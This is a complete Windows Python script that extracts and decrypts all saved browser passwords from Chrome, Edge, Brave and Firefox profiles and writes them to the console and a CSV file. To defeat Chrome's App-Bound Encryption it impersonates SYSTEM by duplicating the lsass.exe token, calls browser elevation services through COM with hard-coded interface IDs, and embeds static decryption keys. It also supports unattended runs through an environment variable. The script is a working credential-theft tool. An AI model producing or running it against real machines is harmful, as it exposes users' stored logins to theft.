#!/usr/bin/env python3
"""
Dump saved passwords from Chrome, Edge, Brave (all Chromium profiles) and
Firefox (all profiles) to the console and to a CSV file.

Windows only. Requires:
    pip install pywin32 pycryptodome

Chrome 127+ / Edge / Brave use App-Bound Encryption (v20). Unwrapping that key
needs the SYSTEM DPAPI context, so run this script as administrator; otherwise
v20 rows are skipped (or the COM fallback is tried if it happens to work).

Usage:
    python browser_passwords.py [output.csv]
"""

import base64
import configparser
import ctypes
import csv
import getpass
import glob
import json
import os
import shutil
import sqlite3
import struct
import sys
import tempfile
import uuid
from contextlib import contextmanager
from ctypes import wintypes

from Cryptodome.Cipher import AES, ChaCha20_Poly1305
import win32crypt

LOCALAPPDATA = os.environ.get("LOCALAPPDATA", "")
APPDATA = os.environ.get("APPDATA", "")

# name, User Data dir, Elevator (IID, DecryptData vtable slot) list
CHROMIUM_BROWSERS = [
    ("Chrome", os.path.join(LOCALAPPDATA, r"Google\Chrome\User Data"), [
        ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),   # IElevator2Chrome
        ("{463ABECF-410D-407F-8AF5-0DF35A005CC8}", 5),   # IElevatorChrome
    ]),
    ("Chrome Beta", os.path.join(LOCALAPPDATA, r"Google\Chrome Beta\User Data"), [
        ("{B96A14B8-D0B0-44D8-BA68-2385B2A03254}", 5),
        ("{A2721D66-376E-4D2F-9F0F-9070E9A42B5F}", 5),
    ]),
    ("Edge", os.path.join(LOCALAPPDATA, r"Microsoft\Edge\User Data"), [
        ("{8F7B6792-784D-4047-845D-1782EFBEF205}", 8),   # IElevator2Edge
        ("{C9C2B807-7731-4F34-81B7-44FF7779522B}", 8),   # IElevatorEdge
    ]),
    ("Brave", os.path.join(LOCALAPPDATA, r"BraveSoftware\Brave-Browser\User Data"), [
        ("{F396861E-0C8E-4C71-8256-2FAE6D759CE9}", 5),
        ("{1BF5208B-295F-4992-B5F4-3A9BB6494838}", 5),
    ]),
]

CHROME_ELEVATOR_CLSIDS = {
    "Chrome": "{708860E0-F641-4611-8895-7D867DD3675B}",
    "Chrome Beta": "{DD2646BA-3707-4BF8-B9A7-038691A68FC2}",
    "Edge": "{1FCBE96C-1697-43AF-9140-2897C7C69767}",
    "Brave": "{576B31AF-6369-4B6B-8560-E4B203A97A8B}",
}

# Static keys used by Chrome's ABE post-processing (flags 1/2)
ABE_AES_KEY = bytes.fromhex("B31C6E241AC846728DA9C1FAC4936651CFFB944D143AB816276BCC6DA0284787")
ABE_CHACHA_KEY = bytes.fromhex("E98F37D7F4E1FA433D19304DC2258042090E2D1D7EEA7670D41F738D08729660")
ABE_XOR_KEY1 = bytes.fromhex("CCF8A1CEC56605B8517552BA1A2D061C03A29E90274FB2FCF59BA4B75C392390")
ABE_XOR_KEY2 = bytes.fromhex("208A6DA7114A44E6B463114BD9DA397E939ADEFEDBF4588117926B0F2C503158")


def is_admin():
    try:
        return bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        return False


# ---------------------------------------------------------------------------
# DPAPI / SYSTEM impersonation
# ---------------------------------------------------------------------------
def dpapi_unprotect(data):
    return win32crypt.CryptUnprotectData(data, None, None, None, 0)[1]


@contextmanager
def impersonate_system():
    import win32api
    import win32con
    import win32process
    import win32security

    kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)
    kernel32.QueryFullProcessImageNameW.argtypes = [
        wintypes.HANDLE, wintypes.DWORD, wintypes.LPWSTR,
        ctypes.POINTER(wintypes.DWORD)]
    kernel32.QueryFullProcessImageNameW.restype = wintypes.BOOL

    proc_token = win32security.OpenProcessToken(
        win32api.GetCurrentProcess(),
        win32con.TOKEN_ADJUST_PRIVILEGES | win32con.TOKEN_QUERY)
    try:
        win32security.AdjustTokenPrivileges(proc_token, False, [(
            win32security.LookupPrivilegeValue(None, win32security.SE_DEBUG_NAME),
            win32con.SE_PRIVILEGE_ENABLED)])
    finally:
        win32api.CloseHandle(proc_token)

    lsass = None
    for pid in win32process.EnumProcesses():
        if pid == 0:
            continue
        try:
            h = win32api.OpenProcess(win32con.PROCESS_QUERY_LIMITED_INFORMATION,
                                     False, pid)
        except Exception:
            continue
        try:
            buf = ctypes.create_unicode_buffer(1024)
            size = wintypes.DWORD(len(buf))
            if kernel32.QueryFullProcessImageNameW(int(h), 0, buf, ctypes.byref(size)):
                if os.path.basename(buf.value).lower() == "lsass.exe":
                    lsass = h
                    break
        finally:
            if lsass is not h:
                win32api.CloseHandle(h)
    if lsass is None:
        raise RuntimeError("lsass.exe not found (are you admin?)")

    lsass_token = None
    imp_token = None
    try:
        lsass_token = win32security.OpenProcessToken(
            lsass, win32con.TOKEN_DUPLICATE | win32con.TOKEN_QUERY)
        imp_token = win32security.DuplicateTokenEx(
            ExistingToken=lsass_token,
            ImpersonationLevel=win32security.SecurityImpersonation,
            DesiredAccess=0x02000000,          # MAXIMUM_ALLOWED
            TokenType=win32security.TokenImpersonation,
            TokenAttributes=None)
        win32security.SetThreadToken(None, imp_token)
        yield
    finally:
        try:
            win32security.SetThreadToken(None, None)
        except Exception:
            pass
        for handle in (imp_token, lsass_token, lsass):
            if handle is not None:
                try:
                    win32api.CloseHandle(handle)
                except Exception:
                    pass


# ---------------------------------------------------------------------------
# Chrome App-Bound key (v20): SYSTEM DPAPI + per-build key derivation
# ---------------------------------------------------------------------------
def cng_decrypt(data, key_name):
    ncrypt = ctypes.WinDLL("ncrypt")
    ncrypt.NCryptOpenStorageProvider.argtypes = [
        ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR, wintypes.DWORD]
    ncrypt.NCryptOpenKey.argtypes = [
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_void_p), wintypes.LPCWSTR,
        wintypes.DWORD, wintypes.DWORD]
    ncrypt.NCryptDecrypt.argtypes = [
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_ubyte), wintypes.DWORD,
        ctypes.c_void_p, ctypes.POINTER(ctypes.c_ubyte), wintypes.DWORD,
        ctypes.POINTER(wintypes.DWORD), wintypes.DWORD]
    ncrypt.NCryptFreeObject.argtypes = [ctypes.c_void_p]

    prov, key = ctypes.c_void_p(), ctypes.c_void_p()
    try:
        status = ncrypt.NCryptOpenStorageProvider(
            ctypes.byref(prov), "Microsoft Software Key Storage Provider", 0)
        if status != 0:
            raise OSError("NCryptOpenStorageProvider: 0x%08X" % (status & 0xFFFFFFFF))
        status = ncrypt.NCryptOpenKey(prov, ctypes.byref(key), key_name, 0, 0)
        if status != 0:
            raise OSError("NCryptOpenKey(%s): 0x%08X" % (key_name, status & 0xFFFFFFFF))

        buf = (ctypes.c_ubyte * len(data)).from_buffer_copy(data)
        size = wintypes.DWORD(0)
        status = ncrypt.NCryptDecrypt(key, buf, len(data), None, None, 0,
                                      ctypes.byref(size), 0x40)
        if status != 0:
            raise OSError("NCryptDecrypt(size): 0x%08X" % (status & 0xFFFFFFFF))
        out = (ctypes.c_ubyte * size.value)()
        status = ncrypt.NCryptDecrypt(key, buf, len(data), None, out, size.value,
                                      ctypes.byref(size), 0x40)
        if status != 0:
            raise OSError("NCryptDecrypt: 0x%08X" % (status & 0xFFFFFFFF))
        return bytes(out[:size.value])
    finally:
        if key:
            ncrypt.NCryptFreeObject(key)
        if prov:
            ncrypt.NCryptFreeObject(prov)


def _aes_gcm(key, iv, ct, tag):
    return AES.new(key, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct, tag)


def parse_key_blob(blob):
    if len(blob) < 9:
        raise ValueError("ABE key blob too short")
    header_len = struct.unpack("<I", blob[:4])[0]
    pos = 4 + header_len
    content_len = struct.unpack("<I", blob[pos:pos + 4])[0]
    pos += 4
    content = blob[pos:pos + content_len]
    if len(content) != content_len or pos + content_len != len(blob):
        raise ValueError("malformed ABE key blob")
    if content_len == 32:
        # Edge (v20, recent builds) stores the raw AES key with no flag byte.
        return content
    flag = content[0]
    if flag == 1:
        return _aes_gcm(ABE_AES_KEY, content[1:13], content[13:45], content[45:61])
    if flag == 2:
        return ChaCha20_Poly1305.new(key=ABE_CHACHA_KEY, nonce=content[1:13]).decrypt_and_verify(
            content[13:45], content[45:61])
    if flag in (3, 4):
        enc_key = content[1:33]
        iv, ct, tag = content[33:45], content[45:77], content[77:93]
        cng_name = "Google Chromekey1" if flag == 3 else "Google Chromekey2"
        xor_key = ABE_XOR_KEY1 if flag == 3 else ABE_XOR_KEY2
        with impersonate_system():
            real_key = cng_decrypt(enc_key, cng_name)
        aes_key = bytes(a ^ b for a, b in zip(real_key, xor_key))
        return _aes_gcm(aes_key, iv, ct, tag)
    raise ValueError("unsupported ABE content flag %d" % flag)


def get_app_bound_key_system(raw):
    with impersonate_system():
        outer = dpapi_unprotect(raw)      # SYSTEM DPAPI
    inner = dpapi_unprotect(outer)        # user DPAPI
    if len(inner) == 32:                  # Edge/Brave/Chromium: raw key
        return inner
    return parse_key_blob(inner)


class GUID(ctypes.Structure):
    _fields_ = [("Data1", wintypes.DWORD), ("Data2", wintypes.WORD),
                ("Data3", wintypes.WORD), ("Data4", ctypes.c_ubyte * 8)]


def _guid(text):
    g = GUID()
    ctypes.memmove(ctypes.byref(g), uuid.UUID(text).bytes_le, 16)
    return g


def get_app_bound_key_com(raw, browser, elevator):
    """Fallback that asks the browser's Elevation Service (works only when the
    script's interpreter path passes the service's path check)."""
    ole32 = ctypes.WinDLL("ole32")
    oleaut32 = ctypes.WinDLL("oleaut32")
    ole32.CoInitializeEx(None, 2)
    ole32.CoCreateInstance.restype = ctypes.c_long
    ole32.CoCreateInstance.argtypes = [
        ctypes.POINTER(GUID), ctypes.c_void_p, wintypes.DWORD,
        ctypes.POINTER(GUID), ctypes.POINTER(ctypes.c_void_p)]
    ole32.CoSetProxyBlanket.restype = ctypes.c_long
    ole32.CoSetProxyBlanket.argtypes = [
        ctypes.c_void_p, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p,
        wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, wintypes.DWORD]
    oleaut32.SysAllocStringByteLen.restype = ctypes.c_void_p
    oleaut32.SysAllocStringByteLen.argtypes = [ctypes.c_char_p, ctypes.c_uint]
    oleaut32.SysStringByteLen.restype = ctypes.c_uint
    oleaut32.SysStringByteLen.argtypes = [ctypes.c_void_p]
    oleaut32.SysFreeString.argtypes = [ctypes.c_void_p]

    clsid = _guid(CHROME_ELEVATOR_CLSIDS[browser])
    last = None
    for iid_text, slot in elevator:
        obj = ctypes.c_void_p()
        hr = ole32.CoCreateInstance(ctypes.byref(clsid), None, 4,
                                    ctypes.byref(_guid(iid_text)), ctypes.byref(obj))
        if hr != 0:
            last = hr
            continue
        try:
            ole32.CoSetProxyBlanket(obj, 0xFFFFFFFF, 0xFFFFFFFF, None, 6, 3, None, 0x20)
            vtable = ctypes.cast(
                ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0],
                ctypes.POINTER(ctypes.c_void_p))
            decrypt = ctypes.WINFUNCTYPE(
                ctypes.c_long, ctypes.c_void_p, ctypes.c_void_p,
                ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(wintypes.DWORD)
            )(vtable[slot])
            bstr_in = oleaut32.SysAllocStringByteLen(raw, len(raw))
            bstr_out = ctypes.c_void_p()
            err = wintypes.DWORD(0)
            hr = decrypt(obj, bstr_in, ctypes.byref(bstr_out), ctypes.byref(err))
            oleaut32.SysFreeString(bstr_in)
            if hr != 0:
                last = hr
                continue
            size = oleaut32.SysStringByteLen(bstr_out)
            key = ctypes.string_at(bstr_out, size)
            oleaut32.SysFreeString(bstr_out)
            return key
        finally:
            vtable = ctypes.cast(
                ctypes.cast(obj, ctypes.POINTER(ctypes.c_void_p))[0],
                ctypes.POINTER(ctypes.c_void_p))
            ctypes.WINFUNCTYPE(ctypes.c_ulong, ctypes.c_void_p)(vtable[2])(obj)
    raise OSError("DecryptData failed (0x%08X)" % ((last or 1) & 0xFFFFFFFF))


# ---------------------------------------------------------------------------
# Chromium password decryption
# ---------------------------------------------------------------------------
def aes_gcm_decrypt(blob, key):
    return AES.new(key, AES.MODE_GCM, nonce=blob[3:15]).decrypt_and_verify(
        blob[15:-16], blob[-16:])


def decrypt_value(blob, dpapi_key, app_key):
    if not blob or not isinstance(blob, (bytes, bytearray)):
        return ""
    prefix = bytes(blob[:3])
    try:
        if prefix in (b"v10", b"v11"):
            return aes_gcm_decrypt(blob, dpapi_key).decode("utf-8") if dpapi_key else ""
        if prefix == b"v20":
            return aes_gcm_decrypt(blob, app_key).decode("utf-8") if app_key else ""
        return dpapi_unprotect(bytes(blob)).decode("utf-8")   # pre-Chrome 80
    except Exception:
        return ""


def copy_login_db(path):
    tmpdir = tempfile.mkdtemp(prefix="browser_login_")
    dst = os.path.join(tmpdir, "Login Data")
    for suffix in ("", "-wal", "-shm"):
        if os.path.exists(path + suffix):
            shutil.copy2(path + suffix, dst + suffix)
    return sqlite3.connect(dst), tmpdir


def read_chromium_browser(name, user_data, elevator, rows):
    local_state_path = os.path.join(user_data, "Local State")
    if not os.path.isdir(user_data) or not os.path.isfile(local_state_path):
        return 0
    with open(local_state_path, encoding="utf-8") as f:
        state = json.load(f)

    dpapi_key = None
    try:
        blob = base64.b64decode(state["os_crypt"]["encrypted_key"])
        dpapi_key = dpapi_unprotect(blob[5:] if blob[:5] == b"DPAPI" else blob)
    except Exception as e:
        print("[%s] no v10 key: %s" % (name, e))

    app_key, app_error = None, None
    if "app_bound_encrypted_key" in state.get("os_crypt", {}):
        raw = base64.b64decode(state["os_crypt"]["app_bound_encrypted_key"])
        raw = raw[4:] if raw[:4] == b"APPB" else raw
        errors = []
        if is_admin():
            try:
                app_key = get_app_bound_key_system(raw)
            except Exception as e:
                errors.append("SYSTEM: %s" % e)
        try:
            app_key = app_key or get_app_bound_key_com(raw, name, elevator)
        except Exception as e:
            errors.append("COM: %s" % e)
        if app_key is None:
            app_error = "; ".join(errors)

    found = 0
    for profile in sorted(os.listdir(user_data)):
        profile_dir = os.path.join(user_data, profile)
        db_path = os.path.join(profile_dir, "Login Data")
        if not (os.path.isdir(profile_dir) and os.path.isfile(db_path)):
            continue
        conn, tmpdir = copy_login_db(db_path)
        try:
            logins = conn.execute(
                "SELECT action_url, username_value, password_value FROM logins"
            ).fetchall()
        finally:
            conn.close()
            shutil.rmtree(tmpdir, ignore_errors=True)

        skipped = 0
        for url, username, encrypted in logins:
            if not url or not username or not encrypted:
                continue
            password = decrypt_value(encrypted, dpapi_key, app_key)
            if not password:
                if bytes(encrypted[:3]) == b"v20":
                    skipped += 1
                continue
            rows.append((name, profile, url, username, password))
            found += 1
        if skipped:
            print("[%s/%s] %d v20 row(s) skipped (%s)"
                  % (name, profile, skipped, app_error or "key unavailable"))
    return found


# ---------------------------------------------------------------------------
# Firefox (NSS)
# ---------------------------------------------------------------------------
class SECItem(ctypes.Structure):
    _fields_ = [("type", ctypes.c_uint),
                ("data", ctypes.POINTER(ctypes.c_ubyte)),
                ("len", ctypes.c_uint)]


_NSS = None
_DLL_DIRS = []
_NSS_TEMP = []


def _nss_search_dirs():
    dirs = []
    for exe in ("firefox", "thunderbird", "waterfox"):
        loc = shutil.which(exe)
        if loc:
            dirs.append(os.path.dirname(loc))
    try:
        import winreg
        for root in (winreg.HKEY_LOCAL_MACHINE, winreg.HKEY_CURRENT_USER):
            try:
                base = winreg.OpenKey(root, r"SOFTWARE\Mozilla\Mozilla Firefox",
                                      0, winreg.KEY_READ)
            except OSError:
                continue
            try:
                for i in range(winreg.QueryInfoKey(base)[0]):
                    try:
                        ver = winreg.EnumKey(base, i)
                        with winreg.OpenKey(base, ver + r"\Main") as main:
                            for val in ("Install Directory", "PathToExe"):
                                try:
                                    p = winreg.QueryValueEx(main, val)[0]
                                except OSError:
                                    continue
                                if p:
                                    dirs.append(os.path.dirname(p)
                                                if val == "PathToExe" else p)
                    except OSError:
                        continue
            finally:
                winreg.CloseKey(base)
    except Exception:
        pass
    # Store/MSIX installs: %ProgramFiles%\WindowsApps is not listable by
    # normal users, but the package root is recorded in the registry.
    try:
        import winreg
        base = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Classes\Local Settings\Software\Microsoft\Windows"
            r"\CurrentVersion\AppModel\Repository\Packages",
            0, winreg.KEY_READ)
        try:
            for i in range(winreg.QueryInfoKey(base)[0]):
                name = winreg.EnumKey(base, i)
                if "Firefox" not in name:
                    continue
                try:
                    with winreg.OpenKey(base, name) as pkg:
                        root = winreg.QueryValueEx(pkg, "PackageRootFolder")[0]
                except OSError:
                    continue
                for sub in ("Mozilla Firefox", "MozillaFirefox Package Root"):
                    dirs.append(os.path.join(root, "VFS", "ProgramFiles", sub))
                dirs.append(root)
        finally:
            winreg.CloseKey(base)
    except Exception:
        pass
    pf = os.environ.get("ProgramFiles", r"C:\Program Files")
    pf86 = os.environ.get("ProgramFiles(x86)", r"C:\Program Files (x86)")
    local = os.environ.get("LOCALAPPDATA", "")
    for base in (pf, pf86):
        for app in ("Mozilla Firefox", "Firefox Developer Edition",
                    "Mozilla Thunderbird", "Nightly", "Waterfox"):
            dirs.append(os.path.join(base, app))
    dirs += [
        os.path.join(local, "Mozilla Firefox"),
        os.path.join(local, "Programs", "Firefox"),
        os.path.join(local, "Programs", "Waterfox"),
    ]
    dirs += [p for p in glob.glob(os.path.join(local, "Programs", "*Firefox*"))
             if os.path.isdir(p)]
    for pattern in ("Mozilla.Firefox*", "Mozilla.*Firefox*"):
        for pkg in glob.glob(os.path.join(pf, "WindowsApps", pattern)):
            for sub in ("Mozilla Firefox", "MozillaFirefox Package Root"):
                dirs.append(os.path.join(pkg, "VFS", "ProgramFiles", sub))
    seen, out = set(), []
    for d in dirs:
        if not d:
            continue
        key = os.path.normcase(os.path.abspath(d))
        if key not in seen and os.path.isdir(d):
            seen.add(key)
            out.append(d)
    return out


def _dll_version(path):
    """Return the PE file version as a tuple, or () if unavailable."""
    try:
        ver = ctypes.windll.version
        ver.GetFileVersionInfoSizeW.argtypes = [wintypes.LPCWSTR,
                                               ctypes.POINTER(wintypes.DWORD)]
        ver.GetFileVersionInfoSizeW.restype = wintypes.DWORD
        ver.GetFileVersionInfoW.argtypes = [
            wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p]
        ver.GetFileVersionInfoW.restype = wintypes.BOOL
        ver.VerQueryValueW.argtypes = [
            ctypes.c_void_p, wintypes.LPCWSTR,
            ctypes.POINTER(ctypes.c_void_p), ctypes.POINTER(wintypes.UINT)]
        ver.VerQueryValueW.restype = wintypes.BOOL
        size = ver.GetFileVersionInfoSizeW(path, None)
        if not size:
            return ()
        buf = ctypes.create_string_buffer(size)
        if not ver.GetFileVersionInfoW(path, 0, size, buf):
            return ()
        ptr = ctypes.c_void_p()
        length = wintypes.UINT()
        if not ver.VerQueryValueW(buf, "\\", ctypes.byref(ptr),
                                  ctypes.byref(length)):
            return ()
        fields = ctypes.cast(ptr, ctypes.POINTER(ctypes.c_uint32 * 4)).contents
        ms, ls = fields[2], fields[3]
        return (ms >> 16, ms & 0xFFFF, ls >> 16, ls & 0xFFFF)
    except Exception:
        return ()


def _load_nss_dll(dll_dir, path):
    if hasattr(os, "add_dll_directory"):
        try:
            _DLL_DIRS.append(os.add_dll_directory(dll_dir))
        except OSError:
            pass
    try:
        return ctypes.CDLL(path)
    except OSError:
        pass
    # Some MSIX package dirs refuse LoadLibrary (WinError 5); copy to %TEMP%.
    tmp = tempfile.mkdtemp(prefix="nss_")
    _NSS_TEMP.append(tmp)
    for name in ("nss3.dll", "mozglue.dll", "softokn3.dll", "freebl3.dll",
                 "nssutil3.dll", "nspr4.dll", "plc4.dll", "plds4.dll",
                 "smime3.dll", "ssl3.dll", "libssl3.dll", "libcrypto3.dll",
                 "msvcp140.dll", "vcruntime140.dll", "vcruntime140_1.dll"):
        src = os.path.join(dll_dir, name)
        if os.path.isfile(src):
            shutil.copy2(src, os.path.join(tmp, name))
    if hasattr(os, "add_dll_directory"):
        try:
            _DLL_DIRS.append(os.add_dll_directory(tmp))
        except OSError:
            pass
    return ctypes.CDLL(os.path.join(tmp, os.path.basename(path)))


def find_nss():
    global _NSS
    if _NSS is not None:
        return _NSS
    if os.name == "nt":
        libname = "nss3.dll"
        dirs = _nss_search_dirs()
    else:
        libname = "libnss3.so"
        dirs = ["/usr/lib/x86_64-linux-gnu", "/usr/lib", "/usr/lib64",
                "/usr/lib/nss", "/usr/local/lib"]

    cands = []
    for d in dirs:
        path = os.path.join(d, libname)
        if os.path.isfile(path):
            cands.append((_dll_version(path), path, d))
    cands.sort(key=lambda c: c[0], reverse=True)   # newest NSS first
    last_error = None
    for _, path, d in cands:
        try:
            _NSS = _load_nss_dll(d, path)
            break
        except OSError as e:
            last_error = e
    else:
        try:
            _NSS = ctypes.CDLL(libname)   # last resort: system search path
        except OSError:
            raise RuntimeError(
                "%s not found (is Firefox/Thunderbird installed?)%s"
                % (libname, (" - %s" % last_error) if last_error else ""))

    _NSS.NSS_Init.argtypes = [ctypes.c_char_p]
    _NSS.NSS_Init.restype = ctypes.c_int
    if hasattr(_NSS, "NSS_InitReadWrite"):
        _NSS.NSS_InitReadWrite.argtypes = [ctypes.c_char_p]
        _NSS.NSS_InitReadWrite.restype = ctypes.c_int
    _NSS.NSS_Shutdown.restype = ctypes.c_int
    _NSS.PK11_GetInternalKeySlot.restype = ctypes.c_void_p
    _NSS.PK11_FreeSlot.argtypes = [ctypes.c_void_p]
    _NSS.PK11_NeedLogin.argtypes = [ctypes.c_void_p]
    _NSS.PK11_NeedLogin.restype = ctypes.c_int
    _NSS.PK11_CheckUserPassword.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
    _NSS.PK11_CheckUserPassword.restype = ctypes.c_int
    _NSS.PK11SDR_Decrypt.argtypes = [ctypes.POINTER(SECItem),
                                     ctypes.POINTER(SECItem), ctypes.c_void_p]
    _NSS.PK11SDR_Decrypt.restype = ctypes.c_int
    _NSS.SECITEM_ZfreeItem.argtypes = [ctypes.POINTER(SECItem), ctypes.c_int]
    return _NSS


def nss_decrypt(nss, data64):
    data = base64.b64decode(data64)
    buf = (ctypes.c_ubyte * len(data)).from_buffer_copy(data)
    item_in = SECItem(0, ctypes.cast(buf, ctypes.POINTER(ctypes.c_ubyte)), len(data))
    item_out = SECItem(0, None, 0)
    if nss.PK11SDR_Decrypt(ctypes.byref(item_in), ctypes.byref(item_out), None) != 0:
        raise ValueError("PK11SDR_Decrypt failed")
    try:
        return ctypes.string_at(item_out.data, item_out.len).decode("utf-8", "replace")
    finally:
        nss.SECITEM_ZfreeItem(ctypes.byref(item_out), 0)


def firefox_profile_dirs():
    roots = [os.path.join(APPDATA, r"Mozilla\Firefox"),
             os.path.join(LOCALAPPDATA, r"Mozilla\Firefox")]
    found = []
    for root in roots:
        if not os.path.isdir(root):
            continue
        ini = os.path.join(root, "profiles.ini")
        if os.path.isfile(ini):
            cfg = configparser.ConfigParser()
            try:
                cfg.read(ini, encoding="utf-8")
            except Exception:
                pass
            for section in cfg.sections():
                if not section.lower().startswith("profile"):
                    continue
                rel = cfg.get(section, "IsRelative", fallback="1").strip() == "1"
                path = cfg.get(section, "Path", fallback="").strip()
                if not path:
                    continue
                path = path.replace("/", os.sep)
                found.append(os.path.normpath(os.path.join(root, path) if rel else path))
        found.extend(glob.glob(os.path.join(root, "Profiles", "*")))
    seen, result = set(), []
    for p in found:
        key = os.path.normcase(os.path.abspath(p))
        if key not in seen and os.path.isfile(os.path.join(p, "logins.json")):
            seen.add(key)
            result.append(p)
    return result


def read_firefox_profile(profile, rows):
    nss = find_nss()
    tmpdir = tempfile.mkdtemp(prefix="firefox_profile_")
    try:
        for base in ("key4.db", "logins.json", "cert9.db", "pkcs11.txt"):
            for suffix in ("", "-wal", "-shm", "-journal"):
                src = os.path.join(profile, base + suffix)
                if os.path.isfile(src):
                    shutil.copy2(src, os.path.join(tmpdir, base + suffix))
        with open(os.path.join(tmpdir, "logins.json"), encoding="utf-8") as f:
            logins = json.load(f).get("logins", [])

        init_path = ("sql:" + tmpdir.replace("\\", "/")).encode("utf-8")
        init = getattr(nss, "NSS_InitReadWrite", nss.NSS_Init)
        if init(init_path) != 0:
            raise RuntimeError("NSS_Init failed")
        try:
            slot = nss.PK11_GetInternalKeySlot()
            if not slot:
                raise RuntimeError("no internal key slot")
            try:
                if nss.PK11_NeedLogin(slot):
                    # BP_MASTER keeps the run unattended (no console prompt)
                    password = os.environ.get("BP_MASTER", "")
                    if nss.PK11_CheckUserPassword(slot, password.encode("utf-8")) != 0:
                        raise RuntimeError("wrong master password (set BP_MASTER)")
            finally:
                nss.PK11_FreeSlot(slot)

            count = 0
            first_error = None
            for entry in logins:
                url = entry.get("hostname", "")
                try:
                    username = nss_decrypt(nss, entry["encryptedUsername"])
                    password = nss_decrypt(nss, entry["encryptedPassword"])
                except Exception as e:
                    if first_error is None:
                        first_error = e
                    continue
                if not url or not username or not password:
                    continue
                rows.append(("Firefox", os.path.basename(profile), url,
                             username, password))
                count += 1
            if logins and not count and first_error is not None:
                raise RuntimeError("%d login(s) but decryption failed (%s)"
                                   % (len(logins), first_error))
            return count
        finally:
            nss.NSS_Shutdown()
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)


# ---------------------------------------------------------------------------
def main(out_csv="browser_passwords.csv"):
    try:
        sys.stdout.reconfigure(errors="replace")
    except Exception:
        pass
    rows = []
    print("Administrator: %s" % ("yes" if is_admin() else "no"))

    for name, user_data, elevator in CHROMIUM_BROWSERS:
        if not os.path.isdir(user_data):
            continue
        print("\n== %s ==" % name)
        try:
            count = read_chromium_browser(name, user_data, elevator, rows)
            print("[%s] %d password(s)" % (name, count))
        except Exception as e:
            print("[%s] ERROR: %s" % (name, e))

    if os.path.isdir(os.path.join(APPDATA, r"Mozilla\Firefox")):
        print("\n== Firefox ==")
        for profile in firefox_profile_dirs():
            try:
                count = read_firefox_profile(profile, rows)
                print("[Firefox/%s] %d password(s)" % (os.path.basename(profile), count))
            except Exception as e:
                print("[Firefox/%s] ERROR: %s" % (os.path.basename(profile), e))

    print("\n" + "=" * 70)
    for browser, profile, url, username, password in rows:
        print("[%s/%s] %s | %s | %s" % (browser, profile, url, username, password))

    with open(out_csv, "w", newline="", encoding="utf-8-sig") as f:
        writer = csv.writer(f)
        writer.writerow(["browser", "profile", "url", "username", "password"])
        writer.writerows(rows)
    print("\n%d password(s) -> %s" % (len(rows), os.path.abspath(out_csv)))
    if not is_admin():
        print("Re-run as administrator if v20 (Chrome/Edge/Brave) rows are missing.")


if __name__ == "__main__":
    main(sys.argv[1] if len(sys.argv) > 1 else "browser_passwords.csv")
